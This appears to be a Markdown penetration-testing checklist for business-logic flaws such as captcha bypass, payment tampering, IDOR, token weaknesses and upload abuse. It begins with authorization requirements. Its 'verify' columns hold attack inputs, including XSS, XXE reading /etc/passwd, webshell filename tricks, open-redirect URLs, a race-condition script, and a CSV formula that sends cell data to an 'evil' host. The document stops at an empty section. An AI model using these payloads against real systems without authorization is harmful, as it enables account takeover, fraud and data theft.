# Business Logic Vulnerability Checklist

> Companion to [SKILL.md](./SKILL.md), [SCENARIOS.md](./SCENARIOS.md), [METHODOLOGY.md](./METHODOLOGY.md). Distilled from instructor-led classes and the original `Logic Vulnerability Checklist.pdf` curriculum, every entry below has a **why** (root cause) and a **verify** (how to reproduce).

Every checklist entry is organised in three columns: `Item | why | verify`. `why` is the root cause of the flaw; `verify` is the minimal set of steps that lets another engineer reproduce it 1:1.

---

## 0. Compliance (first checklist item on every project)

| Item | why | verify |
|---|---|---|
| Written authorization obtained, with clear scope, time window and types of data that may be touched | Cybersecurity Law Art. 22 / Criminal Law Art. 285 require all testing to stay inside the authorized scope | Check the authorization letter; target system inventory; storage path for data-collection logs |
| Test tools are not "designed specifically for intrusion or illegal control" | Criminal Law Art. 285 amendment prohibits providing dedicated intrusion tools | Tool source (github / vendor), stated purpose, whether it is classified as malware |
| No real citizen personal information is touched, stored or transmitted during testing | Cybersecurity Law Art. 38 strictly prohibits illegally obtaining or providing personal information | Real-name / ID-card testing **may only use test identities supplied by the authorizing party**; exported files must be masked |
| Integer overflow / resource exhaustion / high-concurrency flaws only triggered after a second confirmation | These easily take the service down and can escalate to the crime of destroying a computer information system | Second written confirmation + schedule during a low-traffic window |

Reference: 8. Logic Vulnerabilities.pdf page_00001 / page_00002.

---

## 1. Login

| Item | why | verify |
|---|---|---|
| Login endpoint rate-limits or blocks consecutive failures | Otherwise enumeration / credential stuffing is possible | Submit wrong passwords 5~10 times in a row with Burp Intruder and see whether a captcha, IP ban or account lockout triggers |
| Captcha has a TTL (≤ 5 min) and is single-use | Otherwise it can be brute-forced or replayed | Wait for the code to expire before submitting, or submit the same code repeatedly and see whether it is still accepted |
| Captcha is never echoed in plaintext in the response | 8. Logic Vulnerabilities.pdf page_00020 case: JSON `{"randm":9759,"code":0}` hands it over directly | Capture traffic and search the response body for `code`/`randm`/`captcha` fields whose value matches the SMS content |
| No "universal captcha" allowed | Developer leftovers such as `000000`/`123456` are easily abused | Try common universal codes on the login or reset flow |
| Session ID must be reissued after login | Otherwise session fixation is possible | Compare the cookie before and after login and check whether SESSIONID changes |
| Cookie / token carries `HttpOnly` and `Secure` flags and has no predictable sequence | A weak token can be enumerated or forged | Inspect cookie attributes in DevTools; analyse whether the token structure contains plaintext uid / role |
| Empty passwords or bypassed "short-circuit" logins are not allowed | Missing validation allows arbitrary login | Submit `password=` empty; submit `username=admin'/*` etc. |
| Error messages give a uniform, vague reply for "user exists / does not exist" | Otherwise users can be enumerated | Enter a known user and a random user, compare response text, status code and timing |
| Third-party / SSO login callbacks strictly bind the authorization code to the user ID | A callback that trusts the supplied user_id parameter alone leads to account takeover | In the third-party login callback request, change the `uid`/`openid` parameter to the victim's ID and see whether you land in the victim's account |
| `status`/`is_login`/`code` flags in the login response cannot be rewritten client-side to fake a session | The backend never created a session; the frontend decides purely on the response field | Intercept the response, change `success:false` to `true` and `is_login:0` to `1`, and see whether protected pages open |
| Biometric endpoints must include liveness detection and reject static photos / pre-recorded video | Verifying only the feature value without liveness allows media replacement | Submit a legitimate user's static face photo or a screen recording instead of the camera stream, and see whether it is judged as live |
| Hardware key / USB-Key signatures carry a TTL and a single-use nonce | Otherwise old signatures can be replayed and forged keys reused | Intercept one legitimate signed request, replay the old signature or modify the device-id field, and see whether the server rejects it |
| Login/registration `return_url`/`redirect`/`callback` go through a domain allowlist | Otherwise arbitrary off-site phishing | Change `return_url=https://evil.com` and see whether the response Location points outside |

Reference: Logic Vulnerability Checklist.pdf page_00003, 8. Logic Vulnerabilities.pdf page_00019/00020.

---

## 2. Registration

| Item | why | verify |
|---|---|---|
| Backend independently validates the graphical / SMS captcha; frontend validation is only UX | Skipping the frontend is equivalent to skipping verification | Intercept the registration request in Burp, delete the `verifycode` parameter and replay |
| SMS code is strongly bound to the phone number | Without binding, a code sent to A can register B | Capture traffic, change `mobile=A` but keep `code=`A's code`` and see whether it succeeds |
| One email/phone cannot register twice | Missing uniqueness enables account farming and credential stuffing | Register repeatedly with the same email and different usernames; register the same email concurrently |
| Registration endpoint resists brute force (rate + captcha + device fingerprint) | Used to mass-create throwaway accounts | Submit a different username every second with a script and see whether it succeeds |
| Captcha / registration token is not returned in the response | Returning it bypasses verification | Capture traffic and see whether `randm`/`activation_token` is returned directly in the response |
| Official-account / mini-program / internal endpoints have captchas too | "Only the official account is protected" is a high-risk spot | Try endpoints the H5 page does not expose but the App has (Logic Vulnerability Checklist.pdf page_00004) |
| Username/nickname fields filter XSS | Injecting XSS at registration is classic stored XSS | Register with `<script>alert(1)</script>` and check the profile page after login |
| Token / timestamp replay cannot bypass anti-duplication | Otherwise mass duplicate registration is possible | Change the timestamp on the same registration request and replay |
| Re-registering immediately after account deletion with the same username/email must not inherit old entitlements, orders, balance or VIP | The deletion flow does not fully purge associated data/sessions | Delete the account → immediately re-register and log in with the same account, check orders / balance / VIP status |
| Risk rules cover "many similar virtual accounts ordering in bulk" | If risk control watches a single account or a single feature, multiple accounts bypass it | Register N accounts with different emails but the same device/IP, run the abuse action concurrently and see whether it is blocked |
| Multi-step registration verifies server-side that the prerequisite steps actually completed | Otherwise an attacker can POST the last step directly, bypassing email/phone verification | Run one normal registration and capture all requests, then next time send only the "set password" step and see whether it succeeds |

Reference: Logic Vulnerability Checklist.pdf page_00004.

---

## 3. Password Recovery

| Item | why | verify |
|---|---|---|
| Reset tokens are not based on weak randomness | `Windows rand()` max=32768 is enumerable | Check whether the backend generates the token as `md5(rand())`; brute-force locally with a full 0~32768 dictionary (Logic Vulnerability Checklist.pdf page_00011) |
| Reset token is single-use with a short TTL | Otherwise it can be replayed | After a successful reset, reuse the same token to change another password and see whether it is still accepted |
| The "target user" in the reset flow is decided by the server session, not replaceable from the request body | Otherwise user_id can be changed to reset someone else's password | Start your own reset, and at step 4 change `user_id` or `email` in the body to the victim and see whether it succeeds |
| Captcha is strongly bound to the submitted phone number | Without binding you can "receive the code on your own phone, then change the victim's phone number" to finish the reset | Capture traffic, change `phone=victim` but keep `code=`the code you received`` and see whether it passes |
| Old reset tokens are invalidated immediately after an email change | Otherwise "request token → change email → use old token" takeover works | Request a token, immediately change the email, then use the old token and see whether it still works |
| The modified link is bound to the current session/device | Otherwise the reset can be hijacked across devices | Request a token on a desktop browser and use it on a mobile browser; see whether it still completes |
| Every step of the recovery flow strongly verifies that the previous step actually passed (state machine) | Otherwise verification can be skipped and the password changed directly | POST the change-password endpoint directly, without the verification-step flag |
| SMS code is never written into a Cookie / response body | 8. Logic Vulnerabilities.pdf page_00020 type of issue | Capture traffic and search the response body for `"randm"`, `"verify_code"` |
| Reset token is not "fake-encrypted" with reversible encoding such as Base64 | A simple decode yields the plaintext code | Capture the password-reset response, base64/url-decode the suspicious fields; plaintext means you can reset directly |
| Cross-step tokens are not reusable: an email-verification token cannot be fed back into the phone-verification step | The backend only checks token validity, not which step it belongs to | Get a reset_token at step A, skip B/C, pass that token directly at D (set new password) and see whether it succeeds |
| Diff every packet in the recovery flow to find breakpoints | Differences between users/steps often expose token generation patterns or missing validation fields | Compare URL and POST bodies of several reset requests with Burp Comparer; look for predictable timestamp / UID / token |
| A reset_token / captcha appearing in a URL / HTML source / JS string is high severity | Exposing it in the frontend equals bypassing authentication | grep page source and JS files for `token`, `code`, `answer`, `reset_id` |

Reference: Logic Vulnerability Checklist.pdf page_00004/00005/00011.

---

## 4. Captcha

| Item | why | verify |
|---|---|---|
| Endpoint rate-limits per IP / phone / device per unit time | Otherwise SMS bombing | Send 100 requests for the same phone in a row with Burp Repeater and see whether every one still sends |
| Rate limit cannot be bypassed under high concurrency | A naive counter has a race | Fire simultaneously with Burp Turbo Intruder `concurrentConnections=30` and see whether the limit breaks (8. Logic Vulnerabilities.pdf page_00016) |
| "Already sent" is not tracked in a Cookie / JSESSIONID | Deleting the cookie resets it | Capture traffic, delete the Cookie and replay to see whether it succeeds again |
| Phone field is strictly trimmed and length-validated | `13888888888 ` (trailing space), `+86`, `/r/n` etc. bypass | Submit `phone=13888888888 `, `phone=8613888888888`, `phone=13888888888\r\n` |
| Over-long phone numbers are rejected rather than truncated by the gateway | A 12-digit `138888888889` gets cut to the first 11 and still sends | Submit a 12-digit number and see whether an SMS is still sent |
| Captcha is not echoed in the response | 8. Logic Vulnerabilities.pdf page_00020 | Search the response body for digits matching the SMS |
| The same captcha cannot be used multiple times | Otherwise replay | Enter a correct code and submit N times; see whether it succeeds |
| Length is sufficient (6+ digits recommended) to resist brute force | A 4-digit numeric code can be brute-forced within 5 minutes | Brute-force 0000~9999 with Burp Intruder and measure the time |
| No leftover "universal code" | 8. Logic Vulnerabilities.pdf page_00008 | Try `000000`, `123456`, `888888`, `111111` |
| Request is still rejected when the captcha parameter is deleted | The backend must strictly validate that the parameter exists | Delete the `captcha=` parameter in Burp and replay |
| Captcha is bound to the current session/account context and cannot be reused across accounts | Validation that only checks the value can be borrowed | Request a code on account A, enter A's code in account B's next step and see whether it passes |
| Captcha is invalidated immediately after one use; no "used but not destroyed, still replayable" state | Missing the single-use property allows replaying multiple operations | After one successful verification, submit the same captcha again and see whether it is accepted |
| The receiving phone/email parameter cannot be rewritten in the body to an attacker-controlled address | The send-code endpoint does not check that the requester and receiver match | Intercept the "send code" request, change `phone` / `email` to the attacker's address, and see whether the attacker receives the code |

Reference: 8. Logic Vulnerabilities.pdf page_00014~00023, Logic Vulnerability Checklist.pdf page_00007/00008/00009.

---

## 5. Payment and Top-Up

| Item | why | verify |
|---|---|---|
| Server independently validates the amount (does not trust frontend `amount`/`total_price`) | Classic client-controlled parameter | Capture traffic, change `amount=0.01`/`amount=-100`, see whether the order takes effect |
| Payment status is written by the backend from the gateway callback; client `payment_status=paid` is not accepted | 8. Logic Vulnerabilities.pdf page_00005 | Change `payment_status=paid`, `is_paid=1` and see whether the order is marked complete |
| Quantity fields must be positive integers | `quantity:-1` / `quantity:0.02` are both vulnerabilities | `skuQty:0.02` (8. Logic Vulnerabilities.pdf page_00011), `FoodNum:0.01` (page_00012) |
| Quantity fields enforce an upper bound against integer overflow | int32 max+1 = -2147483648 | Submit `quantity=2147483648` and see whether it wraps (8. Logic Vulnerabilities.pdf page_00008) |
| Coupon face value cannot be negative or larger than the item price | `coupon_amount=-100` adds instead of subtracts; `coupon_amount > price` is a free order | Capture traffic and modify the coupon field (8. Logic Vulnerabilities.pdf page_00006) |
| Even when the frontend reports "payment failed", the order detail amount must equal the item price | The order may already exist; top it up with the in-site wallet | After changing the coupon, check order details and try paying with the wallet (8. Logic Vulnerabilities.pdf page_00006) |
| Payment endpoint name / channel goes through allowlist validation | Otherwise swapping in a non-existent endpoint can "succeed" | Change `payment_method=invalid_chan` and check the response (8. Logic Vulnerabilities.pdf page_00007 0x05) |
| Trial endpoint and purchase endpoint are fully isolated | Otherwise "change the trial URL to the purchase one" yields free VIP | Change the trailing `4` (trial) to `3` (purchase) and see whether it still costs 0 (8. Logic Vulnerabilities.pdf page_00008 0x11) |
| Payee `username`/`account_id` is decided by the server session | Otherwise it can be swapped to the victim and charge them | Change `username=victim` and see whether another user's balance is debited (8. Logic Vulnerabilities.pdf page_00008 0x10) |
| Top-up amount precision is not eaten by rounding | 0.019 debits only 0.01 but credits the wallet with 0.02 | Top up 0.019 and observe the actual debit vs. the wallet change (8. Logic Vulnerabilities.pdf page_00013) |
| Server uses integers (cents) rather than floats | Float rounding is the root cause of precision bugs | See whether the amount in the response is `1.99`/`199` |
| Payment callback verifies signature + timestamp + source IP | Otherwise a success notification can be forged | Capture a real callback and forge/resend it locally |
| Callback endpoint is idempotent | Otherwise replay repeats fulfilment | Replay the same callback N times and watch order status / duplicate shipments |
| Cart is locked after payment completes | Otherwise "pay, then add to cart, ship the new cart" | While sitting on the payment page, open another tab, add items, complete payment and see what actually ships |
| User/order substitution attacks are prevented | Payment notifications for multiple orders must be strictly bound to transaction_id | Place a large order and a small order at the same time, then use the small payment notification to confirm the large one |
| Multi-device concurrent sign-up does not grant the new-user discount | The server must lock the user state | Open the new-user discount payment page on several phones at once and complete them one by one (Logic Vulnerability Checklist.pdf page_00012) |
| Time-limited campaigns use server time, not the frontend timestamp | Otherwise changing time bypasses it | Change the `time` parameter in the request to a time outside the campaign (Logic Vulnerability Checklist.pdf page_00013) |
| Critical fields are signed server-side (signature / HMAC) and the signature covers **all** amount-affecting parameters | Otherwise unsigned indirect fields (quantity, discount) can be changed and still take effect | Compare a normal request with a tampered one and find the unsigned fields (Logic Vulnerability Checklist.pdf page_00017) |
| Mobile clients do not hardcode the RSA private key / MD5 secret | Decompiling retrieves it and signatures can be forged | Decompile the APK with jadx and search for `md5`, `RSA`, `SecretKey` strings |
| Currency code `currency` is validated together with the amount; switching to a low-rate currency is rejected | The backend does not reconvert the rate and debits the number directly | In the same payment request change `currency=CNY` to `currency=JPY/RUB/INR`, keep the amount numeric value, and observe the actual debit |
| "Non-item amount" fields such as shipping / handling / discount are validated as positive | `shipping_fee=-500` wipes out the payable amount | Intercept the order request, set shipping / handling / discount fields negative and see whether the order total is reduced |
| The "edit / exchange / pay-the-difference" endpoint after order creation must re-query the current item price | Otherwise create a normal order, then switch the SKU to a cheap item and pay | Create an order → call the edit endpoint to change the item ID to a cheap item → complete payment and observe the actual debit |
| After a refund / cancellation, all virtual entitlements (points, VIP, services, reusable coupons) are reclaimed | The business loop is missing; entitlements already granted survive the refund | Run "purchase → use → refund" and check whether points balance, VIP level and coupon state are restored |
| Payee / merchant / withdrawal account fields are decided by the server session, not replaceable from the body | An attacker can change receiver_account and route funds to their own account | Intercept the withdrawal / transfer request, change `receiver_account` / `merchant_id` and watch where the money goes |
| One successful payment triggers exactly one shipment / one top-up credit | A non-idempotent "simulated payment success callback" can be abused N times | Capture the real success callback or confirmation request, replay it rapidly with Burp Repeater and watch stock/balance changes |
| The system has global risk control for micro-profit abuse such as "0.001 profit per call but 1M calls a day" | The per-call difference is small but accumulates hugely | Estimate per-call margin + endpoint frequency + daily cap and model the cumulative profit |

Reference: 8. Logic Vulnerabilities.pdf page_00004 ~ 00013, Logic Vulnerability Checklist.pdf page_00002/00012/00013/00017/00018.

---

## 6. Coupons, Points, Gift Cards

| Item | why | verify |
|---|---|---|
| A single coupon is single-use and its state is bound to the order | Otherwise the coupon survives order closure and is reused | Create an order → close it → order again and see whether the coupon still works (Logic Vulnerability Checklist.pdf page_00013) |
| The same coupon cannot be applied to multiple orders concurrently | Race it | Submit the same coupon application 20 times in a Burp Repeater Group "Send in parallel" |
| Coupon value range is strictly validated | Prevent `value=-100`, `value=999999` | Capture traffic and change the face value |
| Submitting multiple coupons as an array is rejected | `couponid[0]=A&couponid[1]=B` is a common bypass | Convert the request to array form (see SCENARIOS.md §6.1) |
| Points redemption value has an upper bound and is ≥0 | Otherwise negative points add credit | Change `points=-1000` |
| Referral codes do not form self-loops / infinite chains | Create accounts with throwaway emails → invite each other → infinite rebates | Create accounts A, B, C, fill in each other's referral codes and see whether rebates are credited |
| Gift card / redemption code concurrent redemption is rejected | Classic double-spend scenario | Replay the redemption request in parallel in Burp |
| Lottery draw count / probability cannot be controlled client-side | 8. Logic Vulnerabilities.pdf page_00009 type | Capture traffic and change `chance_count`, `prize_id` |

Reference: Logic Vulnerability Checklist.pdf page_00006/00013, SKILL.md §4.

---

## 7. Order and Cart

| Item | why | verify |
|---|---|---|
| Total amount is recomputed server-side as unit price × quantity; frontend `total` is not trusted | Otherwise changing total sets any payable amount | Capture traffic, modify `total_amount`, observe the actual debit |
| Negative / zero / fractional quantities are rejected | 8. Logic Vulnerabilities.pdf page_00011 / 00012 | `quantity=-1`, `quantity=0`, `quantity=0.02` |
| Stock 0 / near-0 is handled correctly under concurrency | Prevent overselling | Buy the last remaining single unit from multiple threads simultaneously |
| The order state machine only allows legal transitions | Otherwise `PUT status=paid`/`refunded`/`shipped` jumps directly | Call the state-change API directly (see SKILL.md §6) |
| A shipped / completed order cannot roll back to pending payment | Otherwise "cancel a shipped order to farm refunds" | Try to move status backwards |
| Order IDs are not enumerable (UUID rather than auto-increment) | Otherwise iteration reveals other users' orders | Increment `order_id=1..N` and see whether other people's order data comes back |
| Order detail endpoint performs its own ownership check (not only on the ID) | IDOR | Access B's order ID with A's token |
| The same order cannot submit payment concurrently | Otherwise double-spend | Submit the same cart_id concurrently and see whether it creates multiple debits with a single credit |
| Returns/refunds cannot skip merchant review | 8. Logic Vulnerabilities.pdf page_00009 | Call the refund API directly, bypassing review |
| Receipt confirmation is bound to the real shipping address / user confirmation | Otherwise auto-confirmation can be bypassed | Call the confirm-receipt endpoint directly |

Reference: 8. Logic Vulnerabilities.pdf page_00009, Logic Vulnerability Checklist.pdf page_00015/00016.

---

## 8. IDOR / Privilege Escalation

| Item | why | verify |
|---|---|---|
| All APIs go through a Filter / middleware for unified authorization (not just hidden UI entries) | Common Java Web flaw: only Servlet page jumps, no Filter, so every non-login page is accessible unauthenticated | Delete the cookie and hit `/api/*` directly to see whether data still comes back |
| Resource IDs get an ownership check, not just "is logged in" | Classic horizontal IDOR: after login the endpoint takes an ID without an ownership decision | Access B's user_id resource with account A |
| Role fields (role/level) are not modifiable in cookies / request bodies | base64 cookie `uid=admin1` | Change the uid / role field in the cookie and replay |
| RBAC data consistency: after the UI removes a permission, no duplicate rows remain in the sys_menu table | Common backend logic flaw: duplicate sys_menu rows mean revoked permissions never take effect | After revoking a permission, check whether the record still exists in sys_menu |
| Cookie replacement cannot yield admin data | Grabbing an admin cookie for a normal user is escalation — the classic cookie replacement attack | Capture as admin, replay as a normal account using the admin cookie |
| The `/admin/*` Filter uses `request.getServletPath()` rather than `getRequestURI()` | `getRequestURI` does not normalise the path; semicolon truncation defeats the check | Try `/admin/;/login` for a bypass |
| `..//` in the path cannot truncate the Filter | `/FilterDemo/../../index.jsp` truncating the login check is a classic Servlet flaw | Submit `/admin/../../home`, `/admin/..%2F..%2F` and check the response |
| Admin URLs are not exposed / enumerable | Hitting the backend entry directly (e.g. `main.php`) means unauthenticated access | Try common paths `admin.php`, `/admin`, `/manage` |
| Spring Security antMatchers coverage is complete | `.antMatchers("/system/menu/**").hasRole("admin")` matches only the prefix; a missed endpoint path is unauthenticated | grep `@PreAuthorize`, `@RequestMapping` and compare with the config |
| Every "admin-visible data" endpoint checks the requesting user's role | Prevent vertical escalation | Call the admin API with a user token |
| Third-party / internal endpoints require authentication | Exposed `/api/internal/*` is unauthenticated | Probe internal endpoints with nmap / dirsearch |
| Host collision does not expose internal assets | 8, 2022 §20: `host_scan.py` collides virtual hosts revealing injection/upload/IDOR | `python3 host_scan.py -d target.com -t 100` |
| Email / phone change endpoints first verify the old binding credentials (old password / old email code / old phone code) | Skipping the old check and sending `new_email=attacker` takes over the account | Intercept the "change email/phone" request, remove or blank the old-credential fields and see whether the change is still allowed |
| UID is consistent with the session token: a token for A with uid=B in the body is rejected | If the backend looks only at uid, it is horizontal escalation | Keep A's cookie/token, change the body `uid` to B and see whether B's data comes back |
| Multi-entry points (web, app, mini-program, public API) share the same permission policy | Web blocks, app doesn't = bypass via the alternate entry | Test the same restricted function on each surface and compare the permission checks |
| Group / social admin actions (kick, mute, pin) verify server-side the relation between operator and target | Otherwise changing target_uid acts on non-members or the group owner | Intercept the kick request, change `target_uid` to the group owner or a non-member ID and see whether it executes |
| Upgrading/downgrading roles switches permissions completely with no residual RBAC data | Role update logic that only inserts and never deletes pollutes permissions | Demote a user from admin to user, then immediately call an admin API and see whether it still works |
| Hidden share-link IDs / gift IDs / activity IDs are randomised or ACL-protected | Sequential numbers let you iterate other people's private trips or resources | Take one valid ID, increment nearby IDs with Intruder and see whether other users' data comes back |

Reference: common authorization flaw patterns in Java Web Filter / Spring Security (details can be extended in SCENARIOS.md).

---

## 9. Real-Name Authentication and Privacy Compliance

| Item | why | verify |
|---|---|---|
| After real-name verification the status is locked; "deliberately fail the check, get rejected, then edit again" is blocked | 8. Logic Vulnerabilities.pdf page_00029: deliberately wrong ID card → rejected → reset entry | Submit verification with a wrong ID card and see whether the identity can still be changed after rejection |
| N wrong ID-card submissions trigger an automatic lock or manual review | Otherwise replay bypasses anti-addiction | Submit five different wrong ID cards in a row and see whether risk control triggers |
| The server must not trust the frontend `success` field | 8. Logic Vulnerabilities.pdf page_00022/00023: changing `success:true` bypasses the password check to rebind the phone number | Change the response `success:false → true` in Burp and see whether the frontend flow proceeds |
| Changing phone / email first requires the old credentials (password or old phone code) | Missing validation means immediate takeover | POST to the change endpoint directly without the verification field |
| Profile fields cannot be used to modify other users' data | Change user_id to modify someone else's profile | Capture traffic, change `user_id=victim` and see whether it succeeds |
| Avatar / file upload has strict type validation + sandbox | Prevent webshell + XXE | Upload `.php`/`.jsp`, upload a docx containing `<!ENTITY>` |
| Data masking is consistent across endpoints | 8. Logic Vulnerabilities.pdf case: A shows `138****5678`, B shows `1384***5678`, C shows `13845**678`; combining them restores the number | List every endpoint leaking the same field and compare the mask patterns |
| Sensitive fields are not returned in full in responses | A user-info query returns the full password / id_card | Capture login / profile query responses and search for `password`, `身份证` (ID card) |
| Enumeration endpoints have rate limits + behaviour analytics | Prevent ID-number brute force (8. Logic Vulnerabilities.pdf page_00027: different status codes 501/531 reveal validity) | Enumerate incrementing ID numbers in Burp and compare response differences (length/code) |

Reference: 8. Logic Vulnerabilities.pdf page_00022/00023/00027/00028/00029/00030.

---

## 10. VIP / Subscription / Resource Access / Paid Content

| Item | why | verify |
|---|---|---|
| Resource links (video/audio/course files) must be authorized server-side; no direct links in responses | 8. Logic Vulnerabilities.pdf page_00031/00032/00033: capture reveals `previewPullUrl: ...flv`, a direct download for VIP resources | Capture the detail response and search `.flv`, `.mp4`, `.m3u8`, `url`; paste into VLC or the flv.js demo and play |
| Replacing a free course ID with a paid course ID cannot bypass the paywall | Classic IDOR scenario | Capture the free course endpoint and swap the ID for a paid course ID; see whether content comes back too |
| Direct links carry a short-lived signature + Referer + IP check | A plain public link can still be shared | Copy the link into an environment without Referer (curl) and see whether it downloads |
| VIP duration upgrades are idempotent against duplication | Multi-device concurrent pay-the-difference upgrades are locked (Logic Vulnerability Checklist.pdf page_00012) | Click "pay the difference to upgrade" on several devices at once, complete payment and see whether the VIP duration stacks |
| Trial → purchase flows are isolated | Swapping the trial endpoint number grants purchase (8. Logic Vulnerabilities.pdf page_00008) | Change the trailing `/4` to `/3` and see whether it still charges the trial price |
| After a VIP downgrade, premium APIs are rejected immediately | UI hidden ≠ backend rejected | Call the premium API OK while upgraded, then immediately after downgrade and see whether it still returns 200 |
| VIP level fields cannot be changed in the request body | `vip_level=99` in the cookie or body | Capture traffic and modify the corresponding field |

Reference: 8. Logic Vulnerabilities.pdf page_00031~00033, Logic Vulnerability Checklist.pdf page_00012.

---

## 11. URL Redirect / SSO / Third-Party Systems

| Item | why | verify |
|---|---|---|
| Redirect parameters go through an allowlist or accept only a path | Otherwise arbitrary URL redirect phishing | `?url=https://evil.com` and see whether it redirects |
| Validation must cover encoding bypasses | `?`, `@`, `/`, `#`, subdomains, malformed URLs, direct IP access and other techniques (Logic Vulnerability Checklist.pdf page_00015) | Submit `https://target.com@evil.com`, `https://target.com.evil.com`, `https://evil.com/?target.com`, `https://evil.com#target.com`, `https://[::1]/`, `https://0x7f000001/` |
| OAuth callback address is bound to the client, not user input | Otherwise any callback can obtain a token | Change `redirect_uri=evil.com` and see whether a token is issued |
| Webhook callbacks verify signature + timestamp + IP allowlist | Otherwise payment/subscription events can be forged | Forge a callback locally and POST it to `/webhook/*` |
| Third-party account endpoints are not unauthenticated | Logic Vulnerability Checklist.pdf page_00007 third-party system unauthenticated | Delete the cookie and access /third/api/* |
| Third-party application versions have no known CVEs | Outdated components | Check versions with wappalyzer / banner grabbing |

Reference: Logic Vulnerability Checklist.pdf page_00007/00014/00015.

---

## 12. Cookie / Token / Session

| Item | why | verify |
|---|---|---|
| Cookie sets `HttpOnly`, `Secure`, `SameSite=Lax+` | Prevent XSS cookie theft | Check cookie attributes in DevTools |
| Tokens are unpredictable / non-enumerable (≥128-bit random recommended) | Weak randomness is enumerable | Collect several tokens and look for patterns (increment / timestamp + short salt) |
| Tokens have a sensible TTL + single-device / single-client binding | Otherwise one theft gives permanent control | Log in, wait 7 days and retry the same token, or log in on multiple devices and see whether they kick each other |
| All old tokens are invalidated immediately after a password change | Otherwise changing the password is meaningless | Log in on device A, change the password on device B and see whether A is kicked |
| Cookies carry no business-critical state fields | Don't write `is_paid=1` into a cookie | Inspect the cookie for `role`/`is_paid`/`vip` |
| Changing cookie fields cannot affect permissions | 8. Logic Vulnerabilities.pdf page_00017 type of issue | Change `JSESSIONID`, `uid` and observe the response |
| Resetting the cookie does not reset the server-side captcha counter | Otherwise deleting the cookie lifts the block | Delete the cookie, request a captcha again and see whether it succeeds again (8. Logic Vulnerabilities.pdf page_00017) |
| Tokens cannot be generated from client-controllable data (username + timestamp) with a weak algorithm | `md5(username+timestamp)` is a classic forgery point | Capture tokens for several accounts/times, generate with the same algorithm locally, swap and access a protected resource |
| After logout / password change / rebinding, old tokens are globally invalid within 5 seconds | Otherwise stale credentials can still call sensitive APIs | Old device sends a request → new device logs out → old device sends again; check whether it is rejected |
| One-time token / nonce / CSRF token is invalidated immediately after first successful use | Without invalidation sensitive operations can be replayed | Capture a request containing a one-time token and submit it twice; see whether the second is rejected |
| Token use across devices / IPs triggers risk control (anomalous-login alert or forced re-authentication) | Without context binding a stolen token works anywhere | Log in on device A to get a token; call sensitive APIs from device B / another IP / another UA with the same token and see whether it is rejected |

Reference: Logic Vulnerability Checklist.pdf page_00011, SCENARIOS.md §5.3.

---

## 13. Race Condition (horizontal cross-cut)

> For every "single success" attack in the checklist above, ask again: **can concurrency break it?**

| Scenario | Test method |
|------|--------|
| Coupon single-use | Apply 20 times simultaneously with a Repeater Group `Send in parallel` |
| Gift card balance deduction | Turbo Intruder concurrentConnections=30 |
| "One per person" purchase limit | Multiple accounts / IPs claiming simultaneously |
| SMS captcha rate limit | 8. Logic Vulnerabilities.pdf page_00016 case: concurrentConnections=30, requestsPerConnection=10 |
| Multi-device concurrent membership upgrade | Logic Vulnerability Checklist.pdf page_00012 |
| Same-email concurrent registration | Expect "uniqueness constraint enforced"; otherwise two accounts |
| Same cart concurrent checkout | Double-spend |

Reference script:

```python
# Burp Turbo Intruder template
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=30,
                           requestsPerConnection=10,
                           pipeline=False)
    for i in range(30):
        engine.queue(target.req, target.baseInput, gate='race1')
    engine.openGate('race1')
```

---

## 14. Comments and Third-Party Inputs

| Item | why | verify |
|---|---|---|
| Comment fields use parameterized SQL + XSS filtering | POST/Cookie injection + comment XSS | Submit `'`, `<script>` |
| Comments require token / session validation against CSRF | Otherwise comments can be forged | Submit after deleting the referer / token |
| Comment user IDs cannot be enumerated to harvest user info | IDOR | Change `userid=N` and see whether data leaks |
| Comment rate limiting + risk control | Prevent comment spam | Submit at high frequency and see whether it is blocked |

Reference: Logic Vulnerability Checklist.pdf page_00007.

---

## 16. File Upload Business Logic

> Covers only the logic checks of the upload business itself. For generic exploitation chains (webshell / parser bugs / sensitive file read) also load `upload-insecure-files/SKILL.md`.

| Item | why | verify |
|---|---|---|
| Uploads are judged by file signature / magic bytes, not `Content-Type` or extension | Checking only MIME / extension is bypassed by packet edits | Intercept the upload, set `Content-Type` to `image/jpeg` with a PHP body, and see whether it uploads and executes |
| Extension validation rejects double extensions, mixed case, dot truncation, `;` truncation and null bytes | `.php.jpg`, `.Php`, `.php.`, `.php;.jpg`, `.php\x00.jpg` are all common bypasses | Fire one each: `shell.php.jpg` / `shell.Php` / `shell.php%00.jpg` / `shell.php;a=1` |
| Filenames are normalised; `..` / absolute paths / control characters are rejected | `filename=../../webshell.php` writes into the web root | Intercept the upload and change `filename` to `../../webshell.php`; check the landing path |
| The landing path is not controlled by frontend fields | Otherwise arbitrary files can be overwritten | Check whether the request carries `path` / `dir` / `category` fields and try a path outside the business directory |
| Upload storage paths are not enumerable or cross-user overwritable | `/uploads/UID/filename` is hit once the UID is known | Upload `a.png` as A, then upload the same filename as B and see whether A's file is overwritten or written into A's path |
| Server-side image parsing / conversion runs sandboxed with pinned versions | ImageMagick / FFmpeg / Pillow all have RCE history | Upload a JPG with malicious EXIF / payload for a known CVE and watch the server |
| Office / OOXML / PDF uploads are repackaged and inspected: XML validity + dangerous nodes (DDE, macros, external links) stripped | docx is really a ZIP; repackaging it with malicious XML bypasses surface checks | Unzip the `.docx`, modify `[Content_Types].xml` to inject an external entity / DDE, rezip and upload |
| XML / DTD / SVG uploads use a dedicated parser with external entities disabled | Otherwise it is XXE upload | Upload an SVG / docx containing `<!ENTITY x SYSTEM "file:///etc/passwd">` and watch the response or OOB logs |
| Decompression endpoints limit per-file expanded size and zip-bomb ratio | 1KB → 1GB DoS | Upload a `42.zip`-style bomb and monitor server CPU/disk |
| CSV / XLSX content filters formula injection (leading =, +, -, @) | `=SYSTEM("calc")` executes in an Excel macro context | Submit `=cmd|'/c calc'!A1`, `=HYPERLINK("http://evil/?"&A1, "click")` and watch what the downloading party actually sees |
| High-concurrency upload has no "uploading" window that bypasses virus scanning or cleanup | Under concurrency AV cannot scan in time and the malicious file is briefly accessible | Upload the same malicious file concurrently with Burp Intruder while concurrently requesting the URL; see whether you catch an execution window |
| Upload endpoints are subject to rate limits and authentication too | Intranet/backend uploads are the main webshell path | Delete the cookie / use a low-privilege account to upload and see whether it is rejected |

Reference: SKILL.md §11.8, `upload-insecure-files` skill.

---

## 17. CSRF / SSRF / XXE / Out-of-Band / Network-Layer Logic

| Item | why | verify |
|---|---|---|
